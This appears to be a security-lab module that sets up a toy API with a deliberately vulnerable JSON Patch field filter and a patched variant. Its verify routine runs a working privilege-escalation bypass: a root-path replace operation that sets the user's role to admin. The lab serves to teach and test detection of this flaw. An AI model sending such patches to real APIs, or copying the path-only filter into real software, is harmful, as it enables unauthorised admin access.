// Reference lab: a privileged-field filter that inspects JSON Patch operations by path.
// Vulnerable: ops whose path/from starts with /role are refused, but a ROOT replace
// (path "") rewrites the whole document. Patched: the filter compares the resulting
// document's privileged fields with the current ones.
import { client, json, parseBody, serve, sessions } from './_kit.mjs';

export const meta = { playbook: 'json-patch-field-filter-bypass' };
const USERS = new Map([['sam', { password: 'sam-ref-2026' }]]);

// RFC 6902 subset (add, replace, remove, copy, move, test), with the root path "".
const unescape = (t) => t.replace(/~1/g, '/').replace(/~0/g, '~');
function pointer(doc, path) {
  const parts = path.split('/').slice(1).map(unescape);
  const key = parts.pop();
  let parent = doc;
  for (const p of parts) parent = parent?.[p];
  if (parent === undefined || parent === null || typeof parent !== 'object') throw new Error(`bad path ${path}`);
  return { parent, key };
}
function get(doc, path) {
  if (path === '') return doc;
  const { parent, key } = pointer(doc, path);
  return parent[key];
}
function applyPatch(doc, ops) {
  let d = structuredClone(doc);
  for (const op of ops) {
    if (op.path === '' && (op.op === 'replace' || op.op === 'add')) {
      d = structuredClone(op.value);
      continue;
    }
    const value = op.op === 'copy' || op.op === 'move' ? structuredClone(get(d, op.from)) : op.value;
    if (op.op === 'move') {
      const s = pointer(d, op.from);
      delete s.parent[s.key];
    }
    if (op.op === 'test') {
      if (JSON.stringify(get(d, op.path)) !== JSON.stringify(op.value)) throw new Error('test failed');
      continue;
    }
    const { parent, key } = pointer(d, op.path);
    if (op.op === 'remove') delete parent[key];
    else parent[key] = value;
  }
  return d;
}

export function start({ patched }) {
  const auth = sessions(USERS);
  const profiles = new Map([['sam', { username: 'sam', displayName: 'Sam', timezone: 'UTC', role: 'member' }]]);
  return serve((req, res, url, raw) => {
    const { ct, body, invalid } = parseBody(req, raw);
    if (req.method === 'GET' && url.pathname === '/api')
      return json(res, 200, {
        routes: [
          'POST /api/login',
          'GET /api/me',
          'PATCH /api/me  application/json {displayName, timezone}  or  application/json-patch+json (RFC 6902)',
          'GET /api/admin/audit-log  (role admin)',
        ],
      });
    if (req.method === 'POST' && url.pathname === '/api/login') {
      const token = auth.login(body);
      return token ? json(res, 200, { token }) : json(res, 401, { error: 'invalid credentials' });
    }
    const user = auth.user(req);
    if (!user) return json(res, 401, { error: 'login required' });
    const me = profiles.get(user.name);
    if (req.method === 'GET' && url.pathname === '/api/me') return json(res, 200, me);
    if (req.method === 'GET' && url.pathname === '/api/admin/audit-log')
      return me.role === 'admin' ? json(res, 200, { entries: ['AUDIT-LOG-MARKER 2026-12-01 export'] }) : json(res, 403, { error: 'admin only' });
    if (req.method === 'PATCH' && url.pathname === '/api/me') {
      if (invalid || body === undefined) return json(res, 400, { error: 'invalid body' });
      if (ct === 'application/json') {
        if ('role' in body || 'username' in body) return json(res, 403, { error: 'role cannot be changed' });
        for (const k of ['displayName', 'timezone']) if (typeof body[k] === 'string') me[k] = body[k];
        return json(res, 200, me);
      }
      if (ct === 'application/json-patch+json') {
        if (!Array.isArray(body)) return json(res, 400, { error: 'expected an array of operations' });
        if (!patched && body.some((op) => /^\/(role|username)(\/|$)/.test(op.path ?? '') || /^\/(role|username)(\/|$)/.test(op.from ?? '')))
          return json(res, 403, { error: 'role cannot be changed' });
        let next;
        try {
          next = applyPatch(me, body);
        } catch (e) {
          return json(res, 422, { error: e.message });
        }
        if (typeof next !== 'object' || next === null || Array.isArray(next)) return json(res, 422, { error: 'result must be an object' });
        if (patched && (next.role !== me.role || next.username !== me.username)) return json(res, 403, { error: 'role cannot be changed' });
        profiles.set(user.name, { ...next, username: me.username });
        return json(res, 200, profiles.get(user.name));
      }
      return json(res, 415, { error: 'unsupported media type' });
    }
    return json(res, 404, { error: 'not found' });
  });
}

export async function verify(base) {
  const http = client(base);
  const token = (await http('POST', '/api/login', { body: { username: 'sam', password: 'sam-ref-2026' } })).json.token;
  await http('GET', '/api');
  const me = (await http('GET', '/api/me', { token })).json;
  const plain = await http('PATCH', '/api/me', { token, body: { role: 'admin' } });
  const op = await http('PATCH', '/api/me', { token, headers: { 'content-type': 'application/json-patch+json' }, body: [{ op: 'replace', path: '/role', value: 'admin' }] });
  const root = await http('PATCH', '/api/me', {
    token,
    headers: { 'content-type': 'application/json-patch+json' },
    body: [{ op: 'replace', path: '', value: { ...me, role: 'admin' } }],
  });
  const after = (await http('GET', '/api/me', { token })).json;
  const admin = await http('GET', '/api/admin/audit-log', { token });
  return {
    control: plain.status === 403 && op.status === 403,
    controlEvidence: `JSON role ${plain.status}, patch /role ${op.status}`,
    ok: after.role === 'admin' && admin.status === 200,
    evidence: `root replace → ${root.status}, role now ${after.role}, admin route ${admin.status}`,
    steps: ['map-write-surface', 'baseline-filter', 'patch-variants', 'confirm-privilege'],
  };
}
